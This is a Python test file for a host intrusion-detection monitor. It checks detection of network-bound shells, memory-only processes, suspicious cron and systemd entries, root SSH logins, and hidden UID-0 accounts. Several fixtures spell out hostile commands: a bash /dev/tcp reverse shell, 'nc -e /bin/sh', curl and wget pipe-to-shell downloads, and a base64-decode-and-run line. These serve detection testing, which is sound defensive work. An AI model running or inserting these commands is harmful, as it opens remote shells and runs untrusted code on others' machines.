#!/usr/bin/env python3
"""Threats the sensors or the AI panel could not see (2027-01-02): a finding that changed after its verdict, a verdict borrowed from
another machine, a shell wired to the network, a program that exists only in memory, start-up files the panel was told nothing
about, root logins from the internet, and hidden administrator accounts.
Only documentation addresses are used. Run:  swarmsentinel-env/bin/python3 backend/tools/test_blind_spots.py"""
import json
import logging
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import unittest
from datetime import datetime, timedelta, timezone
from unittest import mock

_TMP = tempfile.mkdtemp()
os.environ['DATA_DIR'] = _TMP
os.environ['DATABASE_URL'] = f'sqlite:///{_TMP}/blind-test.db'
os.environ['SSAI_STATE_DB'] = f'{_TMP}/state.db'
os.environ['SSAI_API_KEY'] = KEY = 'testkey-blind'
HERE = os.path.dirname(os.path.abspath(__file__))
BACKEND = os.path.dirname(HERE)
sys.path[:0] = [os.path.join(BACKEND, 'agents'), BACKEND]
import agent_runner as R  # noqa: E402
import change_evidence as C  # noqa: E402
import recall  # noqa: E402

VERDICT = {'consensus_verdict': 'benign', 'ai_count': 3, 'confidence': 90, 'quorum': {'complete': True}}


class AskAgain(unittest.TestCase):
    """The hub hands a finding back to the panel when it is no longer what the panel judged."""
    @classmethod
    def setUpClass(cls):
        import app as app_module
        cls.m = app_module
        cls.app = app_module.app
        cls.client = cls.app.test_client()

    def setUp(self):
        with self.app.app_context():
            self.m.Threat.query.delete()
            self.m.db.session.commit()

    def post(self, **kw):
        body = {'url': '/etc/cron.d/x', 'type': 'persistence-change', 'severity': 'medium', 'description': 'first',
                'detected_by': 'HostHealthAgent', 'node_id': 'srv01', **kw}
        return self.client.post('/api/threats/', json=body, headers={'X-API-Key': KEY}).get_json()

    def put(self, tid, verdict):
        return self.client.put(f'/api/threats/{tid}', json={'ai_verdict': verdict}, headers={'X-API-Key': KEY})

    def waiting(self, severity='medium'):
        r = self.client.get(f'/api/threats/?needs_consensus=true&severity={severity}', headers={'X-API-Key': KEY}).get_json()
        return {t['id']: t for t in r}

    def judged(self, **kw):
        tid = self.post(**kw)['threat']['id']
        self.assertEqual(self.put(tid, {'consensus': dict(VERDICT)}).status_code, 200)
        self.assertNotIn(tid, self.waiting())
        return tid

    def test_a_changed_file_is_judged_again(self):
        tid = self.judged()
        self.post(description='changed: now downloads something')
        self.assertIn(tid, self.waiting())

    def test_a_finding_that_got_worse_is_judged_again(self):
        tid = self.judged(type='brute-force', url='203.0.113.9')
        self.post(type='brute-force', url='203.0.113.9', severity='high', description='20 attempts')
        self.assertIn(tid, self.waiting('high%2B'))

    def test_a_reopened_finding_is_judged_again(self):
        tid = self.judged()
        self.client.put(f'/api/threats/{tid}', json={'status': 'dismissed'}, headers={'X-API-Key': KEY})
        self.post(description='changed again')
        self.assertIn(tid, self.waiting())

    def test_the_same_thing_seen_again_keeps_its_verdict(self):
        tid = self.judged(type='unexpected-listener', url='localhost:9100')
        self.post(type='unexpected-listener', url='localhost:9100')
        self.assertNotIn(tid, self.waiting())

    def test_a_file_that_keeps_changing_the_same_way_does_not_flood_the_panel(self):
        now = datetime.now(timezone.utc).isoformat()
        tid = self.post()['threat']['id']
        self.put(tid, {'consensus': dict(VERDICT, flow={'steps': [{'at': now}]})})
        self.post()
        self.assertNotIn(tid, self.waiting())
        old = (datetime.now(timezone.utc) - timedelta(hours=2)).isoformat()
        self.put(tid, {'consensus': dict(VERDICT, flow={'steps': [{'at': old}]})})
        self.post()
        self.assertIn(tid, self.waiting())

    def test_a_milder_change_keeps_the_verdict(self):
        tid = self.judged(severity='high')
        self.post(severity='low', description='replaced by an update')
        self.assertNotIn(tid, self.waiting('high%2B'))

    def test_an_answer_about_the_old_version_is_refused(self):
        tid = self.post()['threat']['id']
        self.post(description='changed while the panel was thinking')
        self.assertEqual(self.put(tid, {'consensus': dict(VERDICT)}).status_code, 409)
        ask = self.waiting()[tid]['ai_verdict']
        ask = json.loads(ask) if isinstance(ask, str) else ask
        self.assertEqual(self.put(tid, {'consensus': dict(VERDICT), 'answers': ask['panel_status']['at']}).status_code, 200)
        self.assertNotIn(tid, self.waiting())

    def test_a_local_note_does_not_lose_the_request(self):
        tid = self.judged()
        self.post(description='changed')
        self.put(tid, {'analysis': 'text', 'model': 'small'})
        v = self.waiting()[tid]['ai_verdict']
        self.assertEqual((json.loads(v) if isinstance(v, str) else v)['panel_status']['status'], 'asked_again')


class AgentTakesItAgain(unittest.TestCase):
    def agent(self):
        a = R.SwarmConsensusAgent.__new__(R.SwarmConsensusAgent)
        a._processed = R._BoundedSet(100)
        a.DEPLOY_CUTOFF = datetime.now(timezone.utc) - timedelta(minutes=5)
        return a

    def test_a_request_is_taken_even_when_the_finding_was_judged_before(self):
        a = self.agent()
        now = datetime.now(timezone.utc).isoformat()
        t = {'id': 5, 'severity': 'high', 'timestamp': now, 'ai_verdict': None}
        a._processed.add(5)
        self.assertEqual(a._pick_batch([t])[1], 0)
        t = dict(t, timestamp='2026-01-01T00:00:00+00:00', ai_verdict={'panel_status': {'status': 'asked_again', 'at': now}})
        self.assertEqual(a._pick_batch([t])[1], 1)                 # its old time does not put it out of scope either
        a._processed.add(a._ticket(t))
        self.assertEqual(a._pick_batch([t])[1], 0)                 # once per request


class NotBorrowed(unittest.TestCase):
    def test_things_that_belong_to_one_machine_are_never_recalled(self):
        for ind in ('/etc/crontab', 'process://812', 'localhost:4444', '127.0.0.1:4444', 'sudo://alice', 'ssh://distributed'):
            self.assertIsNone(recall.recall_key(ind, 'x'), ind)
        self.assertIsNotNone(recall.recall_key('8.8.4.4:22', 'suspicious-port'))


@unittest.skipUnless(sys.platform.startswith('linux'), 'reads /proc')
class RealProcesses(unittest.TestCase):
    """Real (harmless) processes on this machine, seen by the real scan."""
    def scan(self):
        a = R.ProcessMonitorAgent.__new__(R.ProcessMonitorAgent)
        a.log, a.sent = logging.getLogger('test-blind'), []
        a._submit = lambda **k: a.sent.append(k)
        a._problem = lambda what, exc: self.fail(f'{what}: {exc!r}')
        a.setup()
        a.scan()
        return a.sent

    def of(self, pid):
        return [s for s in self.scan() if s['url'] == f'process://{pid}']

    def start(self, args, **kw):
        p = subprocess.Popen(args, **kw)
        self.addCleanup(p.wait)
        self.addCleanup(p.kill)
        time.sleep(0.3)
        return p

    def test_a_shell_whose_input_is_a_network_connection(self):
        server = socket.socket()
        self.addCleanup(server.close)
        server.bind(('127.0.0.1', 0))
        server.listen(1)
        c = socket.create_connection(server.getsockname())
        peer, _ = server.accept()
        self.addCleanup(c.close)
        self.addCleanup(peer.close)
        p = self.start(['/bin/sh'], stdin=c, stdout=c, stderr=c)
        found = self.of(p.pid)
        self.assertEqual(len(found), 1)
        self.assertIn('network-shell', found[0]['description'])
        self.assertIn(f'127.0.0.1:{server.getsockname()[1]}', found[0]['description'])

    def connection(self):
        server = socket.socket()
        self.addCleanup(server.close)
        server.bind(('127.0.0.1', 0))
        server.listen(1)
        c = socket.create_connection(server.getsockname())
        peer, _ = server.accept()
        self.addCleanup(c.close)
        self.addCleanup(peer.close)
        return c, f'127.0.0.1:{server.getsockname()[1]}'

    def relay(self, name='helper', **kw):
        """A program that gives a shell a terminal and passes everything on, as an upgraded reverse shell does."""
        path = os.path.join(tempfile.mkdtemp(), 'relay.py')
        self.addCleanup(shutil.rmtree, os.path.dirname(path), True)
        with open(path, 'w') as f:
            f.write("import pty\npty.spawn(['/bin/sh'])\n")
        return self.start([name, path], executable=sys.executable, **kw)

    def test_a_network_shell_that_was_given_a_terminal(self):
        c, address = self.connection()
        found = self.of(self.relay(stdin=c, stdout=c, stderr=c).pid)
        self.assertEqual(len(found), 1)
        self.assertIn('network-shell', found[0]['description'])
        self.assertIn(address, found[0]['description'])

    def test_socat_is_reported_only_with_a_shell_on_its_terminal(self):
        c, address = self.connection()
        p = self.relay('socat', stdin=subprocess.PIPE, stdout=subprocess.PIPE, pass_fds=(c.fileno(),))
        self.assertIn(address, self.of(p.pid)[0]['description'])
        with mock.patch.object(R.ProcessMonitorAgent, 'has_shell_child', return_value=False):    # a serial-port bridge
            self.assertEqual(self.of(p.pid), [])

    def test_terminal_programs_are_not_reported(self):
        c, _ = self.connection()
        web = self.relay(stdin=subprocess.PIPE, stdout=subprocess.PIPE, pass_fds=(c.fileno(),))  # a web terminal, an editor
        self.assertEqual(self.of(web.pid), [])
        self.assertEqual(self.of(self.start(['cat'], stdin=c, stdout=c).pid), [])                # a service started per connection
        ssh = self.relay(stdin=c, stdout=c, stderr=c)
        self.assertIsNone(R.ProcessMonitorAgent.terminal_relay(ssh.pid, 'sshd: bob', '/usr/sbin/sshd'))
        self.assertIsNotNone(R.ProcessMonitorAgent.terminal_relay(ssh.pid, 'sshd: bob', '/tmp/sshd'))   # only the real one

    def test_an_ordinary_shell_is_not_reported(self):
        a, b = socket.socketpair()                                  # how some programs talk to a shell on this machine
        self.addCleanup(a.close)
        self.addCleanup(b.close)
        self.assertEqual(self.of(self.start(['/bin/sh'], stdin=a, stdout=a).pid), [])
        self.assertEqual(self.of(self.start(['/bin/sh'], stdin=subprocess.PIPE, stdout=subprocess.PIPE).pid), [])

    def test_a_program_that_exists_only_in_memory(self):
        fd = os.memfd_create('kworker')
        with open(shutil.which('sleep'), 'rb') as f:
            os.write(fd, f.read())
        p = self.start(['sleep', '30'], executable=f'/proc/self/fd/{fd}', pass_fds=(fd,))
        self.addCleanup(os.close, fd)
        self.assertIn('memory-only-program', self.of(p.pid)[0]['description'])

    def test_a_program_deleted_from_a_temp_folder_while_it_runs(self):
        path = os.path.join(tempfile.mkdtemp(dir='/tmp'), 'job')
        self.addCleanup(shutil.rmtree, os.path.dirname(path), True)
        shutil.copy(shutil.which('sleep'), path)
        p = self.start([path, '30'])
        self.assertEqual(self.of(p.pid), [])                        # still there: a program in /tmp alone is not a threat
        os.unlink(path)
        self.assertIn('deleted-temp-program', self.of(p.pid)[0]['description'])


class NetworkShell(unittest.TestCase):
    def test_severity_and_wording_keep_the_direct_check_working(self):
        import live_checks
        a = R.ProcessMonitorAgent.__new__(R.ProcessMonitorAgent)
        a._flagged, a.sent = R._BoundedSet(10), []
        a._submit = lambda **k: a.sent.append(k)
        a._report('network-shell', '77', 'www-data', '/bin/sh -i', 'connected to 203.0.113.7:443', 'critical')
        self.assertEqual(a.sent[0]['severity'], 'critical')
        self.assertEqual(live_checks.process_running(a.sent[0], lambda pid: '/bin/sh -i')['result'], live_checks.CONFIRMED)

    def test_reading_addresses_from_the_kernel_table(self):
        self.assertEqual(R.ProcessMonitorAgent._kernel_address('077100CB:115C'), '203.0.113.7:4444')
        self.assertEqual(R.ProcessMonitorAgent._kernel_address('B80D0120000000000000000005000000:01BB'), '[2001:db8::5]:443')


class Connections(unittest.TestCase):
    HEAD = 'Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n'

    def sent(self, line, path='/usr/bin/x'):
        a = R.SocketWatchAgent.__new__(R.SocketWatchAgent)
        a.log, a.sent = logging.getLogger('test-blind'), []
        a._submit = lambda **k: a.sent.append(k)
        a.setup()
        with mock.patch.object(R.subprocess, 'run', return_value=mock.Mock(stdout=self.HEAD + line)), \
             mock.patch.object(R.intel.STORE, 'match_ip', return_value=None), \
             mock.patch.object(R.ProcessMonitorAgent, 'program_path', side_effect=lambda pid, args: path):
            a._scan_connections()
            a._scan_connections()
        return a.sent

    def test_the_finding_names_the_program(self):
        s = self.sent('0 0 192.168.0.5:50000 8.8.8.8:8888 users:(("miner-ui",pid=9,fd=3))')
        self.assertEqual(len(s), 1)
        self.assertIn('program: miner-ui', s[0]['description'])

    def test_a_shell_connected_to_the_internet_on_an_ordinary_port(self):
        s = self.sent('0 0 192.168.0.5:50000 8.8.8.8:443 users:(("bash",pid=9,fd=3))')
        self.assertEqual([(x['threat_type'], x['severity']) for x in s], [('c2-beacon', 'critical')])

    def test_a_program_in_a_temp_folder_connected_to_the_internet(self):
        line = '0 0 192.168.0.5:50000 8.8.8.8:443 users:(("job",pid=9,fd=3))'
        self.assertEqual([x['severity'] for x in self.sent(line, '/tmp/job')], ['high'])
        self.assertEqual(self.sent(line, '/tmp/.mount_appX/app'), [])            # an AppImage
        self.assertEqual(self.sent(line), [])


class StartupFiles(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.dir, True)
        self.cron = os.path.join(self.dir, 'cron.d')
        os.mkdir(self.cron)
        a = R.HostHealthAgent.__new__(R.HostHealthAgent)
        a.log, a.sent = logging.getLogger('test-blind'), []
        a._submit = lambda **k: a.sent.append(k)
        a.WATCH_PATHS, a.BASELINE_PATH, a.EVIDENCE_LOGS = [], os.path.join(self.dir, 'b.json'), ()
        a.PERSIST_FILES, a.PERSIST_DIRS = (), ((self.cron, 'medium'),)
        a._homes, a._package_owns, a._evidence_lines = (lambda: []), (lambda p: False), (lambda: [])
        a.setup()
        a._check_persistence()
        self.a = a

    def add(self, text, name='job'):
        with open(os.path.join(self.cron, name), 'w') as f:
            f.write(text)
        self.a._check_persistence()
        return self.a.sent[-1]

    def test_a_job_that_downloads_and_runs_is_high_and_says_so(self):
        s = self.add('*/5 * * * * root curl -s https://cdn.example.com/a | bash\n')
        self.assertEqual(s['severity'], 'high')
        self.assertIn('downloads something and runs it at once', s['description'])
        self.assertNotIn('example.com', s['description'])                       # never the file's own text

    def test_an_ordinary_job_stays_medium_and_no_secret_is_sent(self):
        s = self.add('0 3 * * * root /usr/local/bin/backup --password hunter2 > /tmp/backup.log\n')
        self.assertEqual(s['severity'], 'medium')
        self.assertIn('No known attack pattern', s['description'])
        self.assertNotIn('hunter2', s['description'])

    def test_a_link_to_a_pipe_does_not_hang_the_agent(self):
        pipe = os.path.join(self.dir, 'pipe')
        os.mkfifo(pipe)
        os.symlink(pipe, os.path.join(self.cron, 'link'))
        started = time.monotonic()
        self.a._check_persistence()
        self.assertLess(time.monotonic() - started, 2)
        self.assertEqual(len(self.a.sent), 1)

    def test_signs(self):
        import startup_signs as S
        kind = R.ProcessMonitorAgent.classify
        for text, sign in (
                ('@reboot root echo aGk= | base64 -d | sh', S.DECODE_RUN),
                ('@reboot /tmp/.x/run', S.FROM_TEMP),
                ('* * * * * www-data /dev/shm/a', S.FROM_TEMP),
                ('* * * * * python3 /var/tmp/a.py', S.FROM_TEMP),
                ('[Service]\nExecStart=-/var/tmp/agent --quiet', S.FROM_TEMP),
                ('[Service]\nExecStart=/bin/bash -c "bash -i >& /dev/tcp/203.0.113.7/443 0>&1"', S.NET_SHELL),
                ('* * * * * root nc -e /bin/sh 203.0.113.7 443', S.NET_SHELL),
                ('bash <(wget -qO- https://x.example/a)', S.DOWNLOAD_RUN)):
            self.assertIn(sign, S.inspect('/etc/cron.d/x', text, kind)[0], text)
        self.assertEqual(S.inspect('/etc/ld.so.preload', '/usr/lib/x.so')[0], [S.PRELOAD])

    def test_ordinary_files_have_no_signs(self):
        import startup_signs as S
        for text in ('# curl https://x | sh\n0 4 * * * root /usr/bin/find /tmp/cache -delete',
                     '17 * * * * root cd / && run-parts --report /etc/cron.hourly',
                     '5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1',
                     '[Service]\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\nPrivateTmp=yes',
                     'export PATH="$HOME/bin:$PATH"\neval "$(dircolors -b)"\n. "$HOME/.cargo/env"',
                     '[Mount]\nWhat=/var/lib/snapd/snaps/ollama_148.snap\nWhere=/snap/ollama/148',
                     'curl -fsS https://hc.example/ping > /dev/null', 'TMPDIR=/tmp/work'):
            self.assertEqual(S.inspect('/etc/x', text, R.ProcessMonitorAgent.classify)[0], [], text)
        self.assertEqual(S.inspect('/home/a/.ssh/authorized_keys', 'ssh-ed25519 A a\nssh-rsa B b\n')[1], ['it now holds 2 login keys'])
        self.assertIn('it starts /usr/sbin/sshd', S.inspect('/etc/x.service', '[Service]\nExecStart=/usr/sbin/sshd -D')[1])


class Logins(unittest.TestCase):
    def login(self, line):
        a = R.AuthLogAgent.__new__(R.AuthLogAgent)
        a._seen, a._fail_times, a._bf_success = R._BoundedSet(10), R._BoundedDict(10), R._BoundedSet(10)
        a._recent_fails, a._last_spread_alert, a.sent = R.deque(maxlen=10), float('-inf'), []
        a._submit = lambda **k: a.sent.append(k)
        a.handle_line('Jan  2 10:00:00 hub sshd[1]: ' + line)
        return a.sent[0]

    def test_root_or_a_password_from_the_internet_reaches_the_panel(self):
        s = self.login('Accepted publickey for root from 8.8.8.8 port 5000 ssh2: ED25519 SHA256:x')
        self.assertEqual(s['severity'], 'medium')
        self.assertIn('as root', s['description'])
        s = self.login('Accepted password for alice from 8.8.8.8 port 5000 ssh2')
        self.assertEqual(s['severity'], 'medium')
        self.assertIn('with a password', s['description'])

    def test_ordinary_logins_stay_low(self):
        for line in ('Accepted publickey for alice from 8.8.8.8 port 5000 ssh2: ED25519 SHA256:x',
                     'Accepted password for alice from 192.168.0.9 port 5000 ssh2',
                     'Accepted publickey for root from 192.168.0.9 port 5000 ssh2: ED25519 SHA256:x'):
            self.assertEqual(self.login(line)['severity'], 'low', line)


class Accounts(unittest.TestCase):
    NOW = datetime(2027, 1, 2, tzinfo=timezone.utc)
    OLD = 'root:x:0:0:root:/root:/bin/bash\nbob:x:1001:1001::/home/bob:/bin/bash\neve:x:1002:1002::/home/eve:/bin/bash\n'

    def assess(self, new, path='/etc/passwd', old=None):
        return C.assess(path, self.OLD if old is None else old, new, [], self.NOW)

    def test_a_second_root_account_is_grave_even_behind_another_change(self):
        r = self.assess(self.OLD.replace('bob:x:1001:1001::/home/bob:/bin/bash\n', '') + 'zed:x:0:0::/root:/bin/bash\n')
        self.assertTrue(r['grave'])
        self.assertIn('zed', r['reason'])
        r = self.assess(self.OLD.replace('eve:x:1002', 'eve:x:0'))
        self.assertTrue(r['grave'])
        self.assertIn('eve', r['reason'])

    def test_an_emptied_password_is_grave(self):
        self.assertTrue(self.assess('bob::1:0:99999:7:::\n', '/etc/shadow', 'bob:$y$abc:1:0:99999:7:::\n')['grave'])

    def test_an_ordinary_change_is_not(self):
        self.assertFalse(self.assess(self.OLD + 'sam:x:1003:1003::/home/sam:/bin/bash\n').get('grave'))
        self.assertFalse(self.assess(self.OLD.replace('/home/bob:/bin/bash', '/home/bob:/bin/zsh')).get('grave'))


if __name__ == '__main__':
    unittest.main(verbosity=1)
